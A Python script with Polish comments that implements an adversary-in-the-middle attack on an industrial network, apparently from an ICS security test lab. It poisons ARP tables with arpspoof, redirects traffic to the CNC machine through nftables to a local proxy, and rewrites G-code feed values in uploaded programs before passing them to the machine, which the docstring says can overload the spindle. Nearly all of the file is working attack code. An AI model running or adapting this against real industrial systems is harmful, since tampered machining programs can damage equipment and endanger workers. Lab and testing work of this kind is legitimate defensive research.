#!/usr/bin/env python3
"""Podmiana G-code w locie: Adversary-in-the-Middle na kanale stacja CAD -> obrabiarka (T16).

Technika ATT&CK for ICS: T0830 (Adversary-in-the-Middle) + T0843 (Program Download).
Z przejętego hosta w tej samej sieci L2 co dwie ofiary (w v0: stacja CAD i obrabiarka;
w v1 z wnętrza strefy Z1: zapora fw-ot i obrabiarka) zatruwamy ich tablice ARP (arpspoof),
więc ruch do obrabiarki trafia najpierw do nas. Regułą nftables (nat, redirect) przekierowujemy
połączenia na port 8080 obrabiarki do lokalnego proxy. Proxy czyta żądanie `POST /program`,
w ciele G-code podmienia wskazany token (domyślnie posuw frezowania), przelicza `Content-Length`
i wysyła zmieniony program do prawdziwej obrabiarki, a jej odpowiedź odsyła stacji CAD.

Obrabiarka wykonuje zmieniony program (głębszy/szybszy ruch -> inny przebieg prądu, nawet
przeciążenie wrzeciona), a w jej logach `program_wczytany` ma inny skrót (SHA-256) niż stacja CAD
w `program_wyslany` dla tego samego pliku. Bez kontroli integralności ani uwierzytelnienia w kanale
C01 obrabiarka nie ma jak odrzucić podmienionego programu — to istota zagrożenia ZG10.

Narzędzie samo sprząta: po czasie --czas (albo po Ctrl+C) usuwa regułę nftables i kończy arpspoof,
który odbudowuje zatrute wpisy ARP ofiar.

Użycie:
  podmien_gcode.py --ofiara-a <IP stacji CAD/zapory> --ofiara-b <IP obrabiarki> \
      --szukaj F3000 --wstaw F9000 [--port 8080] [--proxy 8081] [--czas 0]
"""

import argparse
import contextlib
import re
import signal
import socket
import subprocess
import sys
import threading

TABELA = "mitm_podmiana"


def interfejs(cel: str) -> str:
    """Interfejs, którym host dochodzi do ofiary (ta sama sieć L2 co obie ofiary)."""
    wynik = subprocess.run(["ip", "-o", "route", "get", cel], capture_output=True, text=True, check=True)
    pola = wynik.stdout.split()
    return pola[pola.index("dev") + 1]


def przekieruj_ciało(dane: bytes, szukaj: bytes, wstaw: bytes) -> tuple[bytes, bool]:
    """Podmienia token w ciele żądania HTTP i uspójnia Content-Length. Zwraca (dane, czy_zmieniono)."""
    rozdzial = dane.find(b"\r\n\r\n")
    if rozdzial == -1 or szukaj not in dane[rozdzial + 4 :]:
        return dane, False
    naglowki, ciało = dane[: rozdzial + 4], dane[rozdzial + 4 :]
    ciało = ciało.replace(szukaj, wstaw)
    naglowki = re.sub(rb"(?i)(Content-Length:) *\d+", rb"\g<1> " + str(len(ciało)).encode(), naglowki)
    return naglowki + ciało, True


def main() -> int:
    parser = argparse.ArgumentParser(description="Podmiana G-code w locie (AiTM) na kanale CAD -> obrabiarka")
    parser.add_argument("--ofiara-a", required=True, help="IP nadawcy G-code (stacja CAD) albo zapory przed obrabiarką")
    parser.add_argument("--ofiara-b", required=True, help="IP obrabiarki (odbiorcy POST /program)")
    parser.add_argument("--szukaj", required=True, help="token G-code do podmiany, np. F3000")
    parser.add_argument("--wstaw", required=True, help="token wstawiany, np. F9000")
    parser.add_argument("--port", type=int, default=8080, help="port HTTP obrabiarki (domyślnie 8080)")
    parser.add_argument("--proxy", type=int, default=8081, help="lokalny port proxy (domyślnie 8081)")
    parser.add_argument("--czas", type=int, default=0, help="czas działania w sekundach (0 = do Ctrl+C)")
    args = parser.parse_args()

    szukaj, wstaw = args.szukaj.encode(), args.wstaw.encode()
    iface = interfejs(args.ofiara_b)
    procesy: list[subprocess.Popen] = []
    licznik = {"podmienione": 0}

    # 1. Przekierowanie połączeń na port obrabiarki do lokalnego proxy (nat, redirect).
    subprocess.run(["nft", "add", "table", "ip", TABELA], check=True)
    subprocess.run(
        ["nft", "add", "chain", "ip", TABELA, "pre", "{ type nat hook prerouting priority dstnat ; policy accept ; }"],
        check=True,
    )
    subprocess.run(
        [
            "nft",
            "add",
            "rule",
            "ip",
            TABELA,
            "pre",
            "ip",
            "daddr",
            args.ofiara_b,
            "tcp",
            "dport",
            str(args.port),
            "redirect",
            "to",
            f":{args.proxy}",
        ],
        check=True,
    )

    # 2. Zatrucie ARP w obie strony: A myśli, że B to my, a B myśli, że A to my.
    for cel, udawany in ((args.ofiara_a, args.ofiara_b), (args.ofiara_b, args.ofiara_a)):
        procesy.append(
            subprocess.Popen(
                ["arpspoof", "-i", iface, "-t", cel, udawany], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
        )

    nasluch = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    nasluch.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    nasluch.bind(("0.0.0.0", args.proxy))
    nasluch.listen(16)

    def pompuj(zrodlo: socket.socket, cel: socket.socket) -> None:
        try:
            while dane := zrodlo.recv(65536):
                cel.sendall(dane)
        except OSError:
            pass
        finally:
            for s in (zrodlo, cel):
                with contextlib.suppress(OSError):
                    s.shutdown(socket.SHUT_RDWR)

    def obsluz(klient: socket.socket, adres: tuple[str, int]) -> None:
        # Wiersz na każde przechwycone połączenie: testy regresji dowodzą po nim, że przekierowanie zadziałało.
        print(f"[podmiana] przechwycono połączenie od {adres[0]}:{adres[1]} do {args.ofiara_b}:{args.port}", flush=True)
        serwer = socket.create_connection((args.ofiara_b, args.port), timeout=5)
        # Pierwszy blok od stacji CAD: nagłówki + ciało G-code. Podmieniamy token i poprawiamy Content-Length.
        bufor = b""
        klient.settimeout(5)
        try:
            while b"\r\n\r\n" not in bufor:
                czesc = klient.recv(65536)
                if not czesc:
                    break
                bufor += czesc
            dlugosc = int(re.search(rb"(?i)Content-Length: *(\d+)", bufor).group(1)) if bufor else 0
            naglowki_do = bufor.find(b"\r\n\r\n") + 4
            while naglowki_do and len(bufor) - naglowki_do < dlugosc:
                czesc = klient.recv(65536)
                if not czesc:
                    break
                bufor += czesc
        except (OSError, AttributeError):
            pass
        klient.settimeout(None)
        bufor, zmieniono = przekieruj_ciało(bufor, szukaj, wstaw)
        if zmieniono:
            licznik["podmienione"] += 1
            print(
                f"[podmiana] {args.ofiara_a} -> {args.ofiara_b}: {args.szukaj} -> {args.wstaw} "
                f"(żądanie nr {licznik['podmienione']})",
                flush=True,
            )
        serwer.sendall(bufor)
        # Dalej przezroczyście: odpowiedź obrabiarki do stacji CAD i ewentualna reszta żądania.
        threading.Thread(target=pompuj, args=(serwer, klient), daemon=True).start()
        pompuj(klient, serwer)

    def sprzataj(*_a) -> None:
        for proces in procesy:
            proces.terminate()
        for proces in procesy:
            try:
                proces.wait(timeout=5)
            except subprocess.TimeoutExpired:
                proces.kill()
        subprocess.run(["nft", "delete", "table", "ip", TABELA], check=False)
        with contextlib.suppress(OSError):
            nasluch.close()
        print(f"[podmiana] koniec: podmieniono {licznik['podmienione']} żądań", flush=True)
        sys.exit(0)

    signal.signal(signal.SIGTERM, sprzataj)
    signal.signal(signal.SIGINT, sprzataj)
    if args.czas > 0:
        signal.signal(signal.SIGALRM, sprzataj)
        signal.alarm(args.czas)

    print(
        f"[podmiana] AiTM na {iface}: {args.ofiara_a} <-> {args.ofiara_b}, podmiana {args.szukaj} -> {args.wstaw} "
        f"na :{args.port} (proxy :{args.proxy})",
        flush=True,
    )
    try:
        while True:
            klient, adres = nasluch.accept()
            threading.Thread(target=obsluz, args=(klient, adres), daemon=True).start()
    except OSError:
        pass
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
